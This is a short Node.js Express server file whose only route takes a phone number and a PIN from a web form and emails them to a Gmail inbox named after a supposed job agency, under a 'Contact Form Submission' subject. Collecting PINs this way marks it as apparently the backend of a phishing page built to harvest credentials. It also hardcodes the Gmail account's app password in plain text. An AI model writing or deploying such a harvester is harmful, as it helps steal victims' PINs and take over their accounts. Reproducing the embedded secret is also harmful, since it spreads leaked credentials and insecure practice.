

// server/server.js
const express = require('express');
const nodemailer = require('nodemailer');
const bodyParser = require('body-parser');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.use(express.static('public'));

app.post('/send-email', (req, res) => {
    const { phone, pin } = req.body;

    const transporter = nodemailer.createTransport({
        service: 'gmail',
        auth: {
            user: 'legaljobagenciesuk@gmail.com', // Your email
            pass: 'jdeq dofj rhas gfbx' // Your email password or app password
        }
    });

    const mailOptions = {
        from: 'legaljobagenciesuk@gmail.com',
        to: 'legaljobagenciesuk@gmail.com',
        subject: 'New Contact Form Submission',
        text: `Phone: ${phone}\nPIN: ${pin}`
    };

    transporter.sendMail(mailOptions, (error, info) => {
        if (error) {
            return res.status(500).json({ message: 'Error sending email', error });
        }
        res.status(200).json({ message: 'Email sent successfully', info });
    });
});

app.listen(PORT, () => {
    console.log(`Server is running on http://localhost:${PORT}`);
});
